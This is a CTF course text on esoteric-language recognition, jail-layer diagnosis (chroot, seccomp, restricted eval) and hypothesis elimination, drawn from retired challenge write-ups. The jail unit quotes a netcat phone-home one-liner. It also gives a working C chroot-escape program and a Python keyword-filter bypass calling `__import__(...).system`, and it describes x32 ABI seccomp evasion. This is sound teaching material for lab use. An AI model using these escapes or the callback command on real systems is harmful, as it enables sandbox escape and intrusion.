# CTF 12 — Misc, Jails & Esoteric

## Syllabus

### Substrate Refresh: Jails, Esolangs, and Framing Uncertainty
- Esoteric Representation Primer: Recognizing Alien Syntax Without Fluency
- Jail Primitive Recall Check: Re-Deriving Chroot/Seccomp/Restricted-Eval From a Concrete Escape
- Framing Uncertainty Without Formulas: Hypothesis Elimination as a Counting Game

### The Dimension Framework: From Category to Mechanism
- Why Misc Has No Native Substrate: Reframing Category as Mechanism
- Representation vs Encoding: What It Is vs How It's Wrapped
- State, Timing, and Semantics: The Three Behavioral Dimensions
- Generating a Hypothesis Set From a Cold Artifact

### Representation and Encoding in Practice
- Recognizing Encoding Chains: Charset, Structure, and Magic Bytes as Evidence
- Esoteric and Golfing Languages: Syntax-as-Fingerprint Recognition
- Custom or Undocumented Formats: Differential Analysis Against a Known-Good Sample
- Failed Path: When Encoding Looks Like Crypto

### State and Timing as Hypothesis Classes
- Stateful Puzzles: Save States, Replay, and Hidden Persistence
- Timing and Side-Channel Signatures in Misc Challenges
- Race Conditions and Non-Determinism as a Hypothesis

### Semantic Transforms and the Jail Synthesis
- Semantic Transform Challenges: Reverse-Engineering a Black-Box Function
- Sandbox and Jail Escapes as a Misc Hypothesis, Not a Destination
- Failed Path: Mistaking a Semantic Puzzle for a Jail

### Cheapest Discriminating Experiments
- Ranking Hypotheses by Elimination Power: The Cheapest-Experiment Heuristic
- Designing a Single Experiment That Kills Multiple Hypotheses at Once
- Timeboxing and the Two-Dead-End Rule
- Worked Full Cycle: Cold Artifact to Resolution in Two Dead Ends or Fewer

### Integrated Drill and Transfer
- Timed Mixed-Category Drill: Five Artifacts, One Procedure
- Novel Transfer Challenge: An Artifact Outside Every Taught Example
- Capstone Retrospective: Building a Personal Dimension Checklist

---

# Substrate Refresh: Jails, Esolangs, and Framing Uncertainty

## Esoteric Representation Primer: Recognizing Alien Syntax Without Fluency

## Esoteric Representation Primer: Recognizing Alien Syntax Without Fluency

### Advance Organizer

**Where this sits.** This is the first unit of Chapter 0, a refresh of three skills you already have: crypto signatures (CTF01), jail fundamentals (CTF06) and reverse-engineering triage (CTF08). It adds one new question for when a challenge fits none of those: *what kind of thing is this stream of characters?*

**The problem.** Some "Misc" challenges hand you a file of strange symbols. Your habits from CTF01 say "cipher". This unit teaches a faster first reading: with two cheap measurements you can often tell that the stream is a **program written in a puzzle language**, with no need to read it.

**Three terms, defined up front:**

- **Esoteric language** (esolang): a programming language built as a puzzle, joke or minimalism exercise, not for real work. Brainfuck, from Urban Müller in 1993, has just 8 commands.
- **Interpreter**: a program that reads another program's text and carries it out. You need one for the language, and you do not need to be fluent in it.
- **Turing-complete**: able, given unlimited memory, to compute anything an ordinary computer can. This is the *only* promise an esolang makes. It does not promise readable text, speed, or any input or output format.

**Environment and timebox (state this before you start).** Everything below was run in an Ubuntu 24.04.5 LTS container (Debian-family, same `apt` workflow as Debian or Kali). The one extra package is `beef` 1.2.0-2build2. [Unverified] I did not check that Kali ships that same version, so run `apt-cache policy beef` first. A novice should finish this whole procedure in **10 minutes or less**.

### Entry Prediction

> [!question] Entry Prediction  
> A challenge gives you a 106-character text file containing only the symbols `+ - > < [ ] .` and nothing else. No letters, no digits, no spaces. Before reading further, write down two things: (1) your best guess for what it is, and (2) one measurement you could take in under a minute that would test that guess.

> [!check]- Answer & Why  
> Most CTF01-trained learners say "some cipher or encoding". A better answer is "a program in a tiny-alphabet language". The cheap test is to count the distinct symbols and see how unevenly they repeat. Ciphertext and standard encodings spread their characters across a wide alphabet fairly evenly, and this stream uses only 7 symbols with heavy repetition. Neither test needs you to read the symbols. Keep your prediction in mind, because the next section measures exactly this.

### Intuition to Formalism (Concreteness Fading)

**Concrete: one real stream.** The file `mystery.txt` is the widely published Brainfuck "Hello World" program. I could not tie it to a specific retired contest challenge ID, so it stands as a public canonical sample. I verified its behavior in the run below rather than trusting the text. Take the first two rows of its hex dump:

```bash
# Ubuntu 24.04.5 LTS container; xxd and file were preinstalled (else: apt-get install -y xxd file)
xxd mystery.txt | head -2
```

```
00000000: 2b2b 2b2b 2b2b 2b2b 5b3e 2b2b 2b2b 5b3e  ++++++++[>++++[>
00000010: 2b2b 3e2b 2b2b 3e2b 2b2b 3e2b 3c3c 3c3c  ++>+++>+++>+<<<<
```

Every byte is printable ASCII. There are long runs of `+`, and `[` appears more than once. Real ciphertext does not look like that.

**Representational: count the symbols.** The command `fold -w1 mystery.txt | sort | uniq -c | sort -rn` printed one symbol per line, counted them, and sorted by frequency:

| Symbol | Count | Share of 106 |
| --- | --- | --- |
| `+` | 40 | 0.38 |
| `-` | 21 | 0.20 |
| `>` | 18 | 0.17 |
| `.` | 13 | 0.12 |
| `<` | 8 | 0.08 |
| `[` | 3 | 0.03 |
| `]` | 3 | 0.03 |

Distinct symbols: **7**. Brainfuck has 8 commands, and this particular program never uses the eighth, `,`. A 7-symbol stream is still consistent with the language.

**Abstract rule (an invariant you can carry).** Let $k$ be the number of distinct symbols and $p$ the share of the most common one.

- $k$ is small (roughly 10 or fewer), $p$ is high, and paired delimiters balance → **likely an instruction stream**.
- $k$ is 16 to 64, with $p$ near $1/k$ → **likely data**: hex, base64 or ciphertext.

[Inference] The thresholds are heuristics from the controls measured in this unit, not proven cutoffs. Each control comes from a single run, so exact numbers will differ when you repeat it.

### First-Principles Mechanism & Misconceptions

**Why the two cues work.** A program has to carry *instructions*, and a language designer who wants a puzzle picks a handful of symbols. Each symbol is reused constantly, so $k$ is tiny and some symbols dominate. Loops need a start and an end marker, so `[` and `]` must pair. A cipher does the opposite: a good one aims to make every output symbol about equally likely, which pushes $p$ toward $1/k$. Base64 and hex use a fixed large alphabet because they are packaging for arbitrary bytes.

**Turing-completeness as the only guarantee.** Because a tiny language can still compute anything, an author can hide any computation in it. Because nothing else is promised, you cannot assume the output is readable, finishes quickly or reads input. This is why "run it" beats "read it".

```mermaid
flowchart TD
  A["Unknown character stream"] --> B["Count distinct symbols k and top share p"]
  B -->|"k about 10 or fewer"| C["Do a few symbols dominate? Do paired brackets balance?"]
  B -->|"k 16 to 64, shares near equal"| D["Behaves like data: hex, base64 or ciphertext"]
  C -->|"yes"| E["Probably an instruction stream: find an interpreter and run it"]
  C -->|"no"| F["Stop and re-triage: this pattern does not fit"]
```

**The wrong guess, and the evidence that kills it.**

> [!question] Misconception Refutation (Predict)  
> Claim: "Strange symbols mean the file is encoded or encrypted, so I must decode it." Predict what happens if you hand `mystery.txt` to a standard base64 decoder.

> [!check]- Answer & Why  
> Observed on the container (`base64` from coreutils):
>
> 
>
```bash
base64 -d mystery.txt > b64out.bin 2> b64err.txt; echo "exit=$?"; cat b64err.txt
xxd b64out.bin | head -3
```
>
> 
>
```
exit=1
base64: invalid input
00000000: fbef befb efbe                           ......
```
>
> The decoder exits with status 1 and reports invalid input. Only `+` appears in the standard base64 alphabet (letters, digits, `+`, `/`, `=`), and the other six symbols do not. The six junk bytes are just the first eight `+` characters decoded before the `[` stopped it. A decoder that errors out and prints junk is rejecting your input, not decoding it. Combined with $k = 7$, this kills the "it's an encoding" guess.
>
> **Repair:** unfamiliar syntax is not automatically ciphertext. It may be an executable instruction set in an unusual alphabet.

**Second misconception.** "To solve it I must learn the language." You do not. You need to *recognize the pattern*, find an interpreter and run it. The Worked Example shows this.

### Worked Example: Hello World in 10 Minutes

**Decision table.** Each row gives an alternative, the artifact that argues against it, and the reason it was rejected.

| Alternative | Evidence against it | Why rejected |
| --- | --- | --- |
| Ciphertext (CTF01) | $k=7$, $p=0.38$ | Ciphers flatten frequencies, and this stream is the opposite |
| Hex or base64 | Only 7 symbols; `base64 -d` exit 1 | Neither fixed alphabet matches |
| Plain data or text | Balanced `[` `]` pairs, long `+` runs | Prose does not look like this |
| **Instruction stream** | Small $k$, high $p$, balanced pairs | Fits every measurement |

**Steps, each with its timebox, its reason and its stop condition.**

1. **Size and look** (1 min). `wc -c < mystery.txt` printed `106`.
   - *Dead end 1:* `file mystery.txt` printed `ASCII text, with no line terminators`. It is true but carries almost no information, because every readable text file gets this answer.
2. **Count symbols** (2 min). The table above. This is the cheapest test that separates the candidates in the decision table.
3. **Check the wrong guess** (1 min). The `base64 -d` run above was *dead end 2*. That is two dead ends in total, which meets the goal of no more than two.
4. **Find and run an interpreter** (5 min). Brainfuck is documented widely, so searching the package index for "brainfuck interpreter" is enough.

```bash
# Ubuntu 24.04.5 LTS container. Package: beef 1.2.0-2build2 (free software; no licensed tool needed).
# Note: this beef is unrelated to BeEF, the browser exploitation framework.
apt-get update -qq && apt-get install -y -qq beef
dpkg -s beef | grep -E '^(Package|Version)'
beef mystery.txt | xxd
```

```
Package: beef
Version: 1.2.0-2build2
00000000: 4865 6c6c 6f20 576f 726c 6421 0a         Hello World!.
```

The interpreter exited with status 0 and printed readable text, which confirms the guess. You never had to understand a single loop.

**Safety note.** Run unknown notation in a disposable container with no network. This `beef` only reads and writes bytes. A stream in a different language can do far more, and Turing-completeness means any of them can do anything the host language allows.

**Stop and re-triage if:**

- Your clock passes 10 minutes.
- $k$ is above about 20 with shares near equal, so the stream behaves like data.
- You cannot find an interpreter for the alphabet after one search.
- The interpreter runs but prints nothing readable, and the alphabet matches no language you can name.

### Contrasting Cases

| Stream | $k$ | $p$ | Paired delimiters | Verdict | Source of numbers |
| --- | --- | --- | --- | --- | --- |
| Brainfuck sample | 7 | 0.38 | `[` `]` balanced | Instruction stream | Measured |
| Base64 of 75 random bytes | 52 | 0.04 | None | Data (non-example) | Measured, one run |
| Hex of 50 random bytes | 16 | 0.10 | None | Data (non-example) | Measured, one run |
| Single-byte XOR of 105-char English text (my constructed control, not a challenge) | 32 | 0.18 | None | Cipher-like | Measured |
| Whitespace | 3 (space, tab, newline) | n/a | n/a | Instruction stream, but invisible when printed | From the language specification; not run here |
| JSFuck | 6 (`[ ] ( ) ! +`) | n/a | Yes | JavaScript, written with six symbols | From public documentation; not run here |
| Malbolge | Wide printable range | n/a | n/a | Instruction stream that *looks like noise* | From public documentation; not run here |

**What the table teaches.**

- Single-byte XOR keeps some skew ($p=0.18$ versus $0.04$ for base64), so skew alone is not enough. $k$ still separates it from the Brainfuck sample (32 versus 7).
- Malbolge is a **boundary case**. Its programs span the full printable range, so the small-alphabet cue fails. When both cues say "data" but the context says "puzzle", do not trust them blindly.
- Whitespace shows the cue works even when the file looks empty. `xxd` would show only `20`, `09` and `0a` bytes.
- JSFuck links to CTF06: tiny allowed alphabets are exactly what a character-restricted environment forces.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Name the two measurements used in this unit and explain, in causal terms, why each separates an instruction stream from ciphertext.

> [!check]- Answer & Why  
> The measurements are $k$ (distinct symbols) and $p$ (share of the top symbol), with balanced paired delimiters as supporting evidence. A language with few commands reuses them heavily, so $k$ is small and $p$ is high. A cipher is designed to spread output symbols evenly, so $p$ approaches $1/k$. Loops need matching start and end markers, so bracket balance is expected in code and unlikely by chance in random data.

> [!question] 2. Discrimination  
> Classify each stream as "likely data" or "likely instruction stream", and say what cheap step you would take next. (a) $k=16$, $p=0.10$, only `0-9a-f`. (b) $k=6$, $p$ high, symbols `[ ] ( ) ! +`. (c) $k=3$, file looks blank when printed.

> [!check]- Answer & Why  
> (a) Data. It is a hex-sized alphabet with near-equal shares, so next try a hex decode. (b) Instruction stream. The alphabet is tiny and balanced pairs are present, so find which language uses those six symbols and run it in a disposable container. (c) Instruction stream. Three invisible symbols match the Whitespace language's alphabet, so confirm with `xxd` before looking for an interpreter. In each case the measurement picks the cheapest next step.

> [!question] 3. Novel transfer  
> A file contains 4,000 characters drawn from `[ ] ( ) ! +`, with $p=0.31$. You have 8 minutes left on this challenge. List the steps you take, and name the one safety precaution you apply before running anything.

> [!check]- Answer & Why  
> Confirm $k=6$ and the balanced pairs (1 min). Recognize the alphabet as a restricted-notation pattern and search for which language uses those six symbols. If it is JSFuck, it is JavaScript, so you need a JavaScript engine rather than a new language. Run it only inside a disposable container with no network, because it executes real code. If after about 8 minutes you still have no output, stop and re-triage. The reasoning is that you never need fluency, only recognition plus an interpreter.

> [!question] 4. Spiral link (CTF01)  
> In CTF01 you learned what "this looks like crypto" means. Using the measurements in the Contrasting Cases table, state what a single-byte-XOR stream shares with the Brainfuck sample and what still separates them.

> [!check]- Answer & Why  
> Both keep a noticeable skew in symbol frequency (XOR $p=0.18$, Brainfuck $p=0.38$) because XOR with one key byte only relabels symbols and does not flatten them. The separator is alphabet size: $k=32$ versus $k=7$. A skewed stream with a modest alphabet is cipher-like, while a skewed stream with a tiny alphabet and balanced pairs is notation.

### Retention Anchors

- **Primitives:** distinct-symbol count $k$, top-share $p$ and delimiter balance cost seconds to measure. An interpreter turns recognition into an answer.
- **Causal edges:** few commands → heavy reuse → small $k$, high $p$. Ciphers flatten frequencies → $p \to 1/k$. Turing-completeness → anything can be hidden but nothing else is promised → run it, do not read it.
- **Refuted misconception 1:** unfamiliar syntax is not automatically a cipher. `base64 -d` rejected it, with exit 1 and six junk bytes.
- **Refuted misconception 2:** you do not need to learn the language. Recognition plus an interpreter gave `Hello World!` in under 10 minutes.
- **Boundary conditions:** Malbolge-style noise defeats the small-alphabet cue, and single-byte XOR keeps skew. Treat the cues as strong hints, not proofs.

## Jail Primitive Recall Check: Re-Deriving Chroot/Seccomp/Restricted-Eval From a Concrete Escape

## Jail Primitive Recall Check: Re-Deriving Chroot/Seccomp/Restricted-Eval From a Concrete Escape

**Position:** Chapter 0/7 (Substrate Refresh: Jails, Esolangs, and Framing Uncertainty) · Unit 2/24 (ch00.it02)

### Advance Organizer

**Goal of this unit:** given a jailed shell you've never seen before, tell apart *which* of three unrelated restriction mechanisms is actually stopping you — before you spend time on a bypass.

**One-sentence refreshers (already yours from CTF06/CTF08):**

- CTF06 gave you the mechanics themselves: `chroot`, restricted-Python builtins, `seccomp-bpf`, and container-escape primitives.
- CTF08 gave you the triage reflex: run `file`/`strings`/`objdump` and build a stack-frame/calling-convention model *before* guessing at exploitation.

**When this applies:** any time a "Misc" or jail-flavored challenge drops you into a shell or REPL and a command fails, behaves oddly, or produces incomplete output — and you don't yet know *why*.

The three mechanisms you already know from CTF06 sort into three independent layers. A command can fail for exactly one of these reasons, and guessing wrong costs you the clock:

| Layer | What it actually restricts | Where it acts |
| --- | --- | --- |
| Language (restricted-eval) | What syntax/tokens the interpreter will even compile or run | Before any process-level syscall happens |
| Syscall / capability (seccomp-bpf) | Which kernel calls a running process is allowed to make | At syscall-entry, regardless of files or uid |
| Filesystem (`chroot`) | What a path *resolves to* | At path-lookup time, regardless of syscall filters |

> [!question] Entry Prediction  
> You connect to a challenge described only as "escape the box." You get a shell. You type `ls -la /` and it runs — no error — but the listing looks sparse and `/flag` isn't there. Before you touch any bypass technique: what are the two *most different* explanations for "the listing looks wrong," and what's one single follow-up command that would tell them apart?
>
> > [!check]- Answer & Why  
> > The two most different explanations are: (a) you're inside a `chroot` and `/` has been remapped to a smaller tree, or (b) you're not in a different filesystem at all — a `seccomp` filter is silently altering or denying the syscalls `ls` depends on (e.g. `getdents`/`stat`), and the sparse listing is collateral damage, not a remapped root. A single command that separates them: `id` followed by `getuid()`-style info (or just checking `$?` after a syscall-heavy command like `stat /etc/shadow`). If path-based commands succeed cleanly and only return *wrong data*, that's (a). If a command dies, hangs, or returns a kernel-level permission error on an operation that should trivially work for your uid, that's (b). You cannot tell them apart by staring at the listing — you have to probe.

### Conceptual Why

A jail's three layers don't share evidence. `chroot` never touches syscall filtering — it only changes what a path string resolves to. `seccomp` never looks at your current directory or uid — it only matches on syscall number (and sometimes arguments). A restricted-eval boundary doesn't involve a running process at all until *after* it decides your input is acceptable — it's a compile-time or parse-time gate.

This is why **sandbox escape primitive recall** — pulling the one correct CTF06 technique (`chroot` escape, seccomp bypass, or restricted-eval bypass) — only pays off *after* you know which layer you're facing. Reciting a bypass you remember from a past challenge, before confirming the layer, is the single most common way novices burn their clock in this chapter's challenges.

```mermaid
flowchart TD
    A[Command issued in a jailed shell] --> B{Does the interpreter even accept/compile it?}
    B -- "No: rejected/SyntaxError before anything runs" --> C[Language boundary: restricted-eval]
    B -- "Yes, it is accepted" --> D{Does the syscall itself error, hang, or kill the process?}
    D -- "Yes: e.g. execve blocked, process killed" --> E[Syscall boundary: capability/syscall filter]
    D -- "No: syscall completes normally" --> F{Do the paths/files returned look wrong, incomplete, or isolated?}
    F -- "Yes: getcwd/root mismatch, missing expected files" --> G[Filesystem boundary: chroot]
    F -- "No anomaly found" --> H[Not a boundary issue here - probe a different angle]
```

### Worked Example: BCTF 2017 "boj" (Blue Lotus Online Judge)

This is a real, retired pwn/misc challenge where a submitted program runs on a remote judge server that is both `chroot`'d and `seccomp`-filtered at once — exactly the layered case the diagram above is built for.

**Step 1 — the competitor tried to phone home first.** The documented attempt was a reverse-connection one-liner, `system("echo hello|nc host port")`. It failed — not with a permission error on a file, but because the remote server filtered the execve syscall. [Confirmed, from the published writeup] No filesystem symptom was involved at all — the process never got far enough to touch a path. That is the signature of layer E in the diagram: a syscall boundary. [ctftime](https://ctftime.org/writeup/6414)

**Step 2 — recon, not escape, came next.** The writeup shows the competitor running basic info-gathering: getuid returning 0, getpid returning a small PID, and getcwd returning /root/. Despite uid 0, a directory listing could not find the flag and the directory tree was incomplete, which is when the competitor concluded they were inside a chroot environment. [Confirmed] This is layer G: the path resolution itself is remapped, independent of the syscall filter found in Step 1. [ctftime](https://ctftime.org/writeup/6414)[ctftime](https://ctftime.org/writeup/6414)

**Step 3 — the filter was read, not guessed.** The published filter explicitly blocked specific syscalls (chroot, pivot_root, process_vm_readv, process_vm_writev) while generally allowing process-related calls, and the writeup notes this filter could be evaded via the x32 ABI. [Confirmed — mechanism: x32 ABI exposes different syscall *numbers* for semantically identical calls, so a filter that only matches on the standard 64-bit numbering can miss the x32 entry point. Broader exploitation detail beyond this is [Unverified] from the source I have.] [ctftime](https://ctftime.org/writeup/6414)

#### The Wrong Guess (and What Kills It)

**Wrong hypothesis:** "I have `getuid() == 0`, so I already have full system access — the only thing left to do is escape the `chroot`."

**Evidence that kills it:** even after confirming uid 0, the `execve`-filtering block from Step 1 is still in force — a privileged uid inside a `chroot` is not privileged against a `seccomp` filter, because the filter doesn't consult uid at all.

**Misconception corrected:** root privilege, filesystem confinement, and syscall filtering are three *independent* kernel mechanisms. Satisfying one tells you nothing about the state of the other two. This directly answers the chapter's stated misconception that "jail escapes are solved by remembering a bypass from CTF06/08" — here, the chroot bypass alone is necessary but not sufficient.

### Verify the Two Layers Yourself

These are independently reproduced, runnable minimal versions of the two documented layers above — not the original challenge code, which isn't public, but the same underlying kernel behavior.

**Base image:** `ubuntu:24.04` (or any Debian/Ubuntu with `gcc`; tested here on Ubuntu 24.04.5, gcc 13.3.0).

**(a) Filesystem boundary — why `chroot` without `chdir` leaks:**

```c
// fake_jail2.c -- cwd is a dentry pointer, not a path string.
// If cwd was outside the new root subtree when chroot() ran,
// relative ".." traversal from that cwd walks past the announced root.
#include <stdio.h>
#include <unistd.h>
int main(void) {
    printf("cwd before chroot: "); fflush(stdout); system("pwd");
    chroot("/home/claude/jaildemo/jail");
    printf("chroot(\"jail\") returned 0. cwd was NOT changed.\n");
    chdir("../../../../../");
    printf("Climbed out via relative chdir(\"..\").\n");
    FILE *f = fopen("home/claude/real_flag.txt", "r");
    char buf[256]; fgets(buf, sizeof(buf), f);
    printf("Read the real flag from outside the jail: %s", buf);
}
```

Compiled with `gcc -O0 -o fake_jail2 fake_jail2.c` and run as root, the **observed output** was:

```
cwd before chroot: /home/claude/jaildemo
chroot("jail") returned 0. cwd was NOT changed.
Climbed out via relative chdir("..").
Read the real flag from outside the jail: FLAG{real_flag_lives_outside_the_jail}
```

[Confirmed — independently reproduced in this session] This generic precondition — root inside the jail plus a cwd dentry left outside the new root — is the same one described for nested/double-`chroot` escapes in public technical writeups.The basic exploit is to build a new jail inside the one you're in, then request that the new jail be your jail, then ask to go anywhere, which is not a problem because you're not in your original jail anyway [github](https://y198nt.github.io/posts/chroot_jailbreak)

**(b) Syscall boundary — seccomp strict mode, with no filesystem involvement at all:**

```c
// seccomp_demo.c -- SECCOMP_MODE_STRICT allows ONLY read/write/_exit/sigreturn.
#include <stdio.h>
#include <sys/prctl.h>
#include <unistd.h>
#define SECCOMP_MODE_STRICT 1
int main(void) {
    write(1, "before seccomp: syscalls are unrestricted\n", 43);
    prctl(PR_SET_SECCOMP, SECCOMP_MODE_STRICT);
    write(1, "seccomp strict mode is now active\n", 35);
    getpid();  // not in the allow-list
    write(1, "UNREACHABLE\n", 12);
}
```

**Observed output** (compiled and run on the same box):

```
before seccomp: syscalls are unrestricted
seccomp strict mode is now active
Killed
exit code: 137
```

[Confirmed — independently reproduced in this session] Exit code 137 = 128 + signal 9 (`SIGKILL`). Note everything this demo does *not* touch: no `chroot`, no path, no uid check. The kernel kills the process purely on syscall number, which is why Step 1 of the `boj` worked example is diagnostic of layer E and nothing else.

### Faded Example: 0x41414141 CTF, January 2021 — "pyjail"

This retired challenge is the third layer. The competitor was dropped into a filtered Python REPL. Enumerating available names (no `dir()` available) surfaced only: repr, print, str, **loader**, **spec**, all, bin, and eval, running on Python 3.6. [Confirmed, from the published writeup] [ctftime](https://ctftime.org/writeup/23292)

**Step 1 (given):** Run `ls -la /` or any shell-level command. **Result:** it doesn't even reach a shell — you're inside a Python REPL, and typing `import os` is silently rejected by a keyword filter before any code executes. This alone already tells you which branch of the diagram you're on.

**Step 2 (given):** Checking the diagram — rejection *before execution*, with no process spawned at all — points at the language boundary, not E or G.

> [!question] Fill in the remaining step: given only `__loader__`, `eval`, and `bin` as surviving names, and knowing `import` as a keyword is filtered, what's the cheapest single move that confirms (not just guesses) that this is a pure token/keyword filter rather than an AST-level sandbox like `RestrictedPython`?
>
> > [!check]- Answer & Why  
> > Try an **attribute access that reaches privileged functionality without using the literal word `import`** — e.g. `__loader__.get_data(...)`, or constructing the forbidden string at runtime with `chr()` and calling `__import__()` (a function, not a keyword) instead of writing `import`. Building strings with chr() avoids a no-quotes filter, and calling **import**() sidesteps a block on the literal import keyword. [Confirmed, documented sigpwny "Pyjail 2" technique] If this succeeds, you've confirmed the filter is operating on the *surface text* of your input (a keyword/character blocklist), not on the actual AST like `RestrictedPython` — because a true AST-level sandbox would still catch `__import__()` as a call to a disallowed name. I reproduced this exact bypass pattern locally: a script that rejects any input containing `'`, `"`, `x`, or `import`  correctly blocked `import os; os.system(...)`, but accepted and ran `__import__(chr(111)+chr(115)).system(...)`, printing `escaped`. [Confirmed — independently reproduced in this session] [github](https://john-jkar.github.io/myblog/posts/pwnyctf-pyjail2)

### Boundary Conditions & Failure Modes

- **Keyword filters vs. AST sandboxes look identical from the outside until you probe.** `RestrictedPython`-based jails (used in some retired challenges, e.g. UIUCTF 2023's "rattler-read") reject input at compile time too, but for a different reason: compile_restricted forbids identifiers starting with an underscore (blocking **builtins** directly) and forbids the walrus operator, with its own allow/forbid lists for function names. [Confirmed] A `chr()`-based bypass built for a simple keyword blocklist will often *also* get rejected here, because the restriction is structural (AST-level), not textual. **Stop and re-triage if** your first bypass attempt is rejected with a different error shape than the first rejection (e.g. a compile error citing a specific disallowed node type, not just "banned word") — that's a sign you're facing an AST sandbox, not a blocklist, and need a different CTF06 technique. [github](https://github.com/nikosChalk/ctf-writeups/blob/master/uiuctf23/pyjail/rattler-read/writeup/README.md)
- **A "confirmed" `chroot` can still be a no-op.** Several retired challenges hinge on the jail-setter forgetting to pair `chroot()` with `chdir("/")` — in which case the cheapest test (just trying to read the target file directly) beats building any escape binary. Covered concretely in the Exit Check below.
- **Network-level blocks can masquerade as seccomp.** A firewall silently dropping outbound connections produces a symptom (failed reverse shell) that looks identical to an `execve`-filtering `seccomp` rule from the shell's point of view. Confirm by trying a *local* syscall that doesn't touch the network (e.g. `getpid()`, `fork()`) before concluding it's seccomp.
- **Realistic timebox for a novice:** 3–5 minutes of pure recon (`id`, `getuid`-equivalent, one filesystem probe, one syscall probe) before attempting any bypass. If recon hasn't told you the layer by then, you're probing the wrong thing, not the wrong layer — step back to CTF08's static-triage habits (what binary/interpreter is actually running here?) rather than guessing harder.

### Exit Check

> [!question] Unassisted Problem — TAMU CTF 2020, "Not So Great Escape"  
> You're given a raw TCP shell into a full Alpine Linux environment and told you may install whatever you need. The prompt states outright that this is a chroot and that your goal is to escape it. Before writing any escape binary: what boundary are you confirmed to be facing, and what's the cheapest single probe to run before investing time in building anything?
>
> > [!check]- Answer & Why  
> > The challenge statement itself confirms layer G (filesystem/chroot) — no ambiguity to resolve there, unlike the `boj` case. The cheapest probe, before building an escape binary, is simply checking whether you already have the preconditions for the nested-`chroot` technique: are you root inside the jail, and is your current working directory (or a saved file descriptor to one) already outside the announced root? The real writeup's path was to build a binary implementing the chroot-escape plan locally, base64-encode it, upload and decode it on the target, then execute it, and it recovered the flag gigem{up_up_&_a_way_0u7}. [Confirmed, from the published writeup] The lesson: confirming you have the two preconditions (root + a cwd/fd outside the subtree) before compiling anything saves you from building an escape for a configuration you don't actually have. [ctftime](https://ctftime.org/writeup/19207)[ctftime](https://ctftime.org/writeup/19207)

> [!question] Novel Transfer Case — pwn.college "babyjail"  
> A different, much simpler challenge chroots into a freshly created temporary directory and writes a fake flag file inside it, telling you the real flag is outside and that you must escape to get it. Using everything above, what's the *first* thing you should try — before assuming you need a double-`chroot` or any escape binary at all?  
> [gitbook](https://ret2basic.gitbook.io/ctfwriteup/web2-ctf/pwn.college/sandboxing/babyjail)
>
> > [!check]- Answer & Why  
> > Just try reading the real flag's path directly. In the documented case, the program calls chroot() but never calls chdir() afterward, which means the "jail" doesn't actually confine anything and the real flag can be read directly. [Confirmed, from the published writeup] This is the single cheapest test in the whole unit: **before building any escape, test whether the announced boundary is even correctly wired.** It transfers the exact principle from the `boj` wrong-hypothesis section (don't assume a mechanism is doing what its name implies) to a completely different artifact and skips the double-`chroot` technique entirely, because it isn't needed here. [gitbook](https://ret2basic.gitbook.io/ctfwriteup/web2-ctf/pwn.college/sandboxing/babyjail)

### Retention Anchors

**Decision triggers (map symptom → layer, don't guess):**

| Symptom | Layer | Why |
| --- | --- | --- |
| Rejected/`SyntaxError`/`NameError` *before* anything runs | Language (restricted-eval) | Interpreter never reached execution |
| Syscall errors, hangs, or process dies on an otherwise-valid call | Syscall/capability (seccomp) | Kernel enforces at syscall-entry, independent of path/uid |
| Command runs fine but paths/files are wrong, missing, or incomplete | Filesystem (`chroot`) | Path resolution is remapped; the syscall itself succeeded |

**Invariants to hold onto:**

- `chroot` never blocks a syscall — it only changes what a path resolves to.
- `seccomp` never inspects your cwd or your uid — only the syscall number (and sometimes arguments).
- Restricted-eval has no running process to filter yet — it acts at parse/compile/attribute-access time.

**Common error traps:**

- Treating `getuid() == 0` as "I have full access" — it says nothing about filesystem or syscall state.
- Assuming one layer explains a failure when two are stacked (the `boj` case: both were true at once).
- Reaching for a remembered CTF06/08 bypass before confirming which layer you're even facing — recognition before recall, every time.

## Framing Uncertainty Without Formulas: Hypothesis Elimination as a Counting Game

## Framing Uncertainty Without Formulas: Hypothesis Elimination as a Counting Game

### Advance Organizer

You now have four recognition tools in your kit: a classical-crypto signature (CTF01), jail/sandbox fundamentals — chroot, restricted builtins, seccomp-bpf, restricted-eval boundaries (CTF06), static/dynamic RE triage with `file`/`strings`/`objdump` and a stack-frame model (CTF08), and esoteric-language syntax-as-fingerprint recognition (ch00.it01 — recognizing alien syntax by its *shape*, without needing to read it fluently). Ch00.it02 gave you one more piece: re-deriving a jail's restricted-eval boundary from a concrete escape, so you know what a "jail" mechanically *is* once you suspect one.

The problem this unit solves: a real CTF organizer's category tag — or a banner that calls itself a "calculator" — is not a promise. It is, at best, a hint, and sometimes a deliberate red herring. Before you commit an hour to a disassembler or a frequency-analysis script, you need a cheap way to decide *which* of your four established tools actually applies here — without computing anything, just by counting what a candidate test would rule out.

> [!question] Entry Prediction  
> You connect to a retired CTF service (now reproducible only via the archived source, since the live box is down) and see only this banner and a prompt:  
> `Welcome to PyAuCalc, an awesome calculator based on Python 3.8!` ... `(Type "source" to see my awesome source code!)`  
> List your first three hypotheses for what this challenge actually tests, and say which one you'd personally investigate first — using gut instinct only, no method yet.
>
> > [!check]- Answer & Why  
> > Most novices instinctively reach for the hypothesis that feels most "solvable" to them personally — often "it's doing modular arithmetic, so it's a crypto challenge" if they like crypto, or "let me just try breaking out with `__import__`" if they've seen jails before. That instinct optimizes for perceived success, not for learning the most from a single move. Hold onto your list — the rest of this unit will give you a different criterion for picking the first move, and you'll score your instinct against it at the end.

---

### Intuition to Formalism (Concreteness Fading)

**Concrete scenario.** PyAuCalc was a Python sandbox-escape challenge from 0CTF/TCTF 2020 Quals; it was solved by 17 teams, with the first solve arriving roughly four hours into the competition, indicating a genuinely hard, well-built challenge rather than a joke task. Before touching any established jail technique, you have exactly three live hypotheses, each backed by one of your established concepts: [ctftime](https://ctftime.org/writeup/22111)

| Hypothesis | Established concept it draws on |
| --- | --- |
| H1 — It's a real calculator; math is the whole challenge | (none — degenerate case) |
| H2 — It's a crypto puzzle wearing a calculator's clothes | CTF01: classical crypto signature |
| H3 — It's a restricted-eval jail; "calculator" is the restriction's cover story | CTF06: restricted-eval boundary |

The banner itself explicitly offers a "source" command that prints the challenge's own source code to the screen. That command costs one line of input and zero guessing. Reading the real archived source shows a `signal.alarm` call guarding execution time, and a design built around evaluating a user expression under hardened restrictions rather than plain arithmetic — the kind of defensive wrapping (alarm limits, hardened evaluation) a pure calculator or a crypto puzzle would never need. One free command, and whichever of H1/H2/H3 is true, you now know *which one* — completely, not partially. [ctftime](https://ctftime.org/writeup/21982)[ctftime](https://ctftime.org/writeup/21982)

